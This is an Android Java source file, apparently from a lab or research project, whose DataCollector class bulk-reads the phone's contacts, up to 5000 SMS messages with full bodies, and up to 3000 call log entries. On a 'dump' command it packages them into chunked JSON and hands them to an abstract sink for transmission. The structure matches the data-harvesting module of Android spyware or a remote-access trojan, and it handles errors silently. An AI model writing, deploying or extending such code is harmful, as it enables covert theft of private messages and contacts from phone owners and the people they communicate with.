package com.zeroagent.lab;

import android.content.ContentResolver;
import android.content.Context;
import android.database.Cursor;
import android.provider.CallLog;
import android.provider.ContactsContract;
import android.provider.Telephony;

import org.json.JSONArray;
import org.json.JSONObject;

/** Reads SMS, contacts and call logs through the ContentResolver after the user granted access. */
public class DataCollector {
    public interface Sink {
        void send(String json);

        void error(String kind, String message);
    }

    private static final int CHUNK = 250;
    private static final int MAX_SMS = 5000;
    private static final int MAX_CALLS = 3000;

    private final Context context;
    private final Sink sink;

    public DataCollector(Context context, Sink sink) {
        this.context = context.getApplicationContext();
        this.sink = sink;
    }

    public void dump(String kind) {
        if (kind == null) {
            return;
        }
        switch (kind) {
            case "contacts":
                contacts();
                break;
            case "sms":
                sms();
                break;
            case "calls":
                calls();
                break;
            default:
                sink.error(kind, "unknown dump kind");
        }
    }

    private void contacts() {
        JSONArray batch = new JSONArray();
        int part = 0;
        try {
            ContentResolver cr = context.getContentResolver();
            Cursor c = cr.query(ContactsContract.CommonDataKinds.Phone.CONTENT_URI,
                    new String[]{
                            ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME,
                            ContactsContract.CommonDataKinds.Phone.NUMBER,
                            ContactsContract.CommonDataKinds.Phone.TYPE
                    }, null, null, ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME + " ASC");
            if (c == null) {
                sink.error("contacts", "null cursor");
                return;
            }
            try {
                while (c.moveToNext()) {
                    JSONObject o = new JSONObject();
                    o.put("name", c.getString(0) == null ? "" : c.getString(0));
                    o.put("number", c.getString(1) == null ? "" : c.getString(1));
                    o.put("type", c.getInt(2));
                    batch.put(o);
                    if (batch.length() >= CHUNK) {
                        send("contacts", part++, batch, false);
                        batch = new JSONArray();
                    }
                }
            } finally {
                c.close();
            }
            send("contacts", part, batch, true);
        } catch (SecurityException se) {
            sink.error("contacts", "permission denied");
        } catch (Throwable t) {
            sink.error("contacts", String.valueOf(t.getMessage()));
        }
    }

    private void sms() {
        JSONArray batch = new JSONArray();
        int part = 0;
        int count = 0;
        try {
            ContentResolver cr = context.getContentResolver();
            Cursor c = cr.query(Telephony.Sms.CONTENT_URI,
                    new String[]{
                            Telephony.Sms.ADDRESS,
                            Telephony.Sms.BODY,
                            Telephony.Sms.DATE,
                            Telephony.Sms.TYPE,
                            Telephony.Sms.READ
                    }, null, null, Telephony.Sms.DATE + " DESC");
            if (c == null) {
                sink.error("sms", "null cursor");
                return;
            }
            try {
                while (c.moveToNext() && count < MAX_SMS) {
                    JSONObject o = new JSONObject();
                    o.put("address", c.getString(0) == null ? "" : c.getString(0));
                    o.put("body", c.getString(1) == null ? "" : c.getString(1));
                    o.put("date", c.getLong(2));
                    o.put("type", c.getInt(3));
                    o.put("read", c.getInt(4) == 1);
                    batch.put(o);
                    count++;
                    if (batch.length() >= CHUNK) {
                        send("sms", part++, batch, false);
                        batch = new JSONArray();
                    }
                }
            } finally {
                c.close();
            }
            send("sms", part, batch, true);
        } catch (SecurityException se) {
            sink.error("sms", "permission denied");
        } catch (Throwable t) {
            sink.error("sms", String.valueOf(t.getMessage()));
        }
    }

    private void calls() {
        JSONArray batch = new JSONArray();
        int part = 0;
        int count = 0;
        try {
            ContentResolver cr = context.getContentResolver();
            Cursor c = cr.query(CallLog.Calls.CONTENT_URI,
                    new String[]{
                            CallLog.Calls.NUMBER,
                            CallLog.Calls.CACHED_NAME,
                            CallLog.Calls.TYPE,
                            CallLog.Calls.DATE,
                            CallLog.Calls.DURATION
                    }, null, null, CallLog.Calls.DATE + " DESC");
            if (c == null) {
                sink.error("calls", "null cursor");
                return;
            }
            try {
                while (c.moveToNext() && count < MAX_CALLS) {
                    JSONObject o = new JSONObject();
                    o.put("number", c.getString(0) == null ? "" : c.getString(0));
                    o.put("name", c.getString(1) == null ? "" : c.getString(1));
                    o.put("type", c.getInt(2));
                    o.put("date", c.getLong(3));
                    o.put("duration", c.getLong(4));
                    batch.put(o);
                    count++;
                    if (batch.length() >= CHUNK) {
                        send("calls", part++, batch, false);
                        batch = new JSONArray();
                    }
                }
            } finally {
                c.close();
            }
            send("calls", part, batch, true);
        } catch (SecurityException se) {
            sink.error("calls", "permission denied");
        } catch (Throwable t) {
            sink.error("calls", String.valueOf(t.getMessage()));
        }
    }

    private void send(String kind, int part, JSONArray items, boolean last) {
        try {
            JSONObject msg = new JSONObject();
            msg.put("t", "dump");
            msg.put("kind", kind);
            msg.put("part", part);
            msg.put("last", last);
            msg.put("items", items);
            sink.send(msg.toString());
        } catch (Throwable ignored) {
        }
    }
}
